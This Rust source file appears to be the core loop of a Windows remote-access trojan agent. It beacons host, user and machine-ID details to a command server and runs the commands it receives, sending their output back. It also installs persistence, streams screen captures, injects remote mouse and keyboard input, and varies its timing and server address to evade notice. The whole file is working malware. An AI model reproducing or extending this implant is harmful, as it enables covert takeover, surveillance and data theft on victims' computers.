use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Mutex;

use crate::cfg::AgentConfig;
use crate::persist::{agent_id_remember, persist_ok, persist_try};
use crate::util::{hostname, json_get_int, json_get_string, machine_guid, os_label, url_encode_form, username};

static HB_SYNC: Mutex<String> = Mutex::new(String::new());
static HB_ID: Mutex<String> = Mutex::new(String::new());
static HB_LAST: AtomicU64 = AtomicU64::new(0);

pub struct PollResult {
    pub agent_id: String,
    pub job_id: String,
    pub command: String,
    pub rd_input: String,
    pub persist_task: String,
    pub persist_file: String,
    pub persist_want: i32,
    pub rd_watch: i32,
}

fn poll_once(cfg: &AgentConfig, persist_ack: bool) -> Option<PollResult> {
    let mut body = format!(
        "a=p&i={}&h={}&u={}&o={}",
        url_encode_form(&cfg.agent_id),
        url_encode_form(&hostname()),
        url_encode_form(&username()),
        url_encode_form(&os_label())
    );
    if !cfg.build_tag.is_empty() {
        body.push_str(&format!("&bt={}", url_encode_form(&cfg.build_tag)));
    }
    let mid = machine_guid();
    if !mid.is_empty() {
        body.push_str(&format!("&m={}", url_encode_form(&mid)));
    }
    if cfg.autostart && !persist_ack {
        body.push_str("&as=1");
    }
    let response = crate::http::post_form(&cfg.sync_url, &body)?;
    if response.contains("\"e\":1") || response.contains("\"e\": 1") {
        return None;
    }
    let mut job = json_get_string(&response, "j");
    if job.is_empty() {
        job = json_get_string(&response, "job");
    }
    let mut command = json_get_string(&response, "c");
    if command.is_empty() {
        command = json_get_string(&response, "cmd");
    }
    let agent_id = json_get_string(&response, "i");
    if agent_id.is_empty() {
        return None;
    }
    Some(PollResult {
        agent_id,
        job_id: job,
        command,
        rd_input: json_get_string(&response, "ri"),
        persist_task: json_get_string(&response, "at"),
        persist_file: json_get_string(&response, "af"),
        persist_want: json_get_int(&response, "ap", 0),
        rd_watch: json_get_int(&response, "rd", 0),
    })
}

pub fn poll(cfg: &AgentConfig) -> Option<PollResult> {
    static PERSIST_ACK: AtomicU64 = AtomicU64::new(0);
    let persist_ack = PERSIST_ACK.load(Ordering::Relaxed) != 0;
    if cfg.sync_url.is_empty() {
        return None;
    }
    let mut n = 0u32;
    loop {
        if let Some(p) = poll_once(cfg, persist_ack) {
            if cfg.autostart {
                PERSIST_ACK.store(1, Ordering::Relaxed);
            }
            return Some(p);
        }
        n = n.saturating_add(1);
        crate::sleep_ms(300 + (n % 5) * 80);
        heartbeat_tick();
    }
}

pub fn send_output(cfg: &AgentConfig, job_id: &str, output: &str) -> bool {
    if cfg.agent_id.is_empty() || job_id.is_empty() {
        return false;
    }
    let body = format!(
        "a=o&i={}&j={}&o={}",
        url_encode_form(&cfg.agent_id),
        url_encode_form(job_id),
        url_encode_form(output)
    );
    let mut n = 0u32;
    loop {
        if crate::http::post_form(&cfg.sync_url, &body).is_some() {
            return true;
        }
        n = n.saturating_add(1);
        crate::sleep_ms(300 + (n % 5) * 80);
        heartbeat_tick();
    }
}

pub fn send_frame(cfg: &AgentConfig, jpeg: &[u8], w: i32, h: i32, sw: i32, sh: i32) -> bool {
    if cfg.agent_id.is_empty() || jpeg.is_empty() {
        return false;
    }
    let mut body = format!("F {} {w} {h} {sw} {sh}\n", cfg.agent_id).into_bytes();
    body.extend_from_slice(jpeg);
    crate::http::post_raw(&cfg.sync_url, "application/octet-stream", &body).is_some()
}

pub fn bind_heartbeat(cfg: &AgentConfig) {
    if let Ok(mut s) = HB_SYNC.lock() {
        *s = cfg.sync_url.clone();
    }
    if let Ok(mut i) = HB_ID.lock() {
        *i = cfg.agent_id.clone();
    }
}

fn heartbeat(sync: &str, id: &str) -> bool {
    if id.is_empty() || sync.is_empty() {
        return false;
    }
    let body = format!("a=h&i={}", url_encode_form(id));
    crate::http::post_form(sync, &body).is_some()
}

pub fn heartbeat_tick() {
    let sync = HB_SYNC.lock().ok().map(|s| s.clone()).unwrap_or_default();
    let id = HB_ID.lock().ok().map(|s| s.clone()).unwrap_or_default();
    if id.is_empty() || sync.is_empty() {
        return;
    }
    let now = unsafe { windows_sys::Win32::System::SystemInformation::GetTickCount64() };
    let last = HB_LAST.load(Ordering::Relaxed);
    if last != 0 && now.saturating_sub(last) < 8000 {
        return;
    }
    HB_LAST.store(now, Ordering::Relaxed);
    heartbeat(&sync, &id);
}

pub fn run(mut cfg: AgentConfig) -> i32 {
    crate::pe::detach_shell();
    let mut persist_done = false;
    let mut ok_polls = 0u32;
    bind_heartbeat(&cfg);
    loop {
        crate::morph::runtime_tick(&mut cfg.poll_ms);
        if crate::cfg::CHAIN_ON {
            if let Some(u) = crate::chain::resolve_sync_url() {
                if u != cfg.sync_url {
                    cfg.sync_url = u;
                    bind_heartbeat(&cfg);
                }
            }
        }
        if cfg.sync_url.is_empty() {
            crate::sleep_ms(400);
            continue;
        }
        match poll(&cfg) {
            None => {
                if cfg.autostart && !persist_done && ok_polls >= 1 {
                    persist_done = persist_try("", "", 2);
                }
                crate::sleep_ms(400);
                continue;
            }
            Some(p) => {
                ok_polls = ok_polls.saturating_add(1);
                if !p.agent_id.is_empty() {
                    cfg.agent_id = p.agent_id.clone();
                    agent_id_remember(&cfg);
                    if let Ok(mut i) = HB_ID.lock() {
                        *i = cfg.agent_id.clone();
                    }
                }
                if !p.rd_input.is_empty() {
                    crate::rd::apply_input(&p.rd_input);
                }
                let want = p.persist_want > 0 || cfg.autostart;
                if want && ok_polls >= 1 {
                    if persist_done && !persist_ok("", "") {
                        persist_done = false;
                    }
                    if !persist_done {
                        persist_done = persist_try("", "", 2);
                    }
                }
                if !p.command.is_empty() && !p.job_id.is_empty() {
                    let op = if p.command.starts_with('{') {
                        json_get_string(&p.command, "op")
                    } else {
                        String::new()
                    };
                    let skip_rd = p.rd_watch > 0 && matches!(op.as_str(), "rd.frame" | "rd.click" | "rd.key");
                    if skip_rd {
                        send_output(&cfg, &p.job_id, "{\"ok\":1,\"skipped\":1}");
                    } else if op == "smap" {
                        let output = crate::smap::smap_run(&cfg, &p.job_id, &json_get_string(&p.command, "url"));
                        heartbeat_tick();
                        send_output(&cfg, &p.job_id, &output);
                        heartbeat_tick();
                    } else {
                        let output = crate::exec::dispatch(&p.command, cfg.max_output);
                        heartbeat_tick();
                        send_output(&cfg, &p.job_id, &output);
                        heartbeat_tick();
                    }
                }
                if p.rd_watch > 0 {
                    if let Some((jpeg, w, h, sw, sh)) = crate::rd::capture_jpeg(p.rd_watch) {
                        send_frame(&cfg, &jpeg, w, h, sw, sh);
                    }
                }
                crate::sleep_ms(if p.rd_watch > 0 { 8 } else { cfg.poll_ms });
            }
        }
    }
}
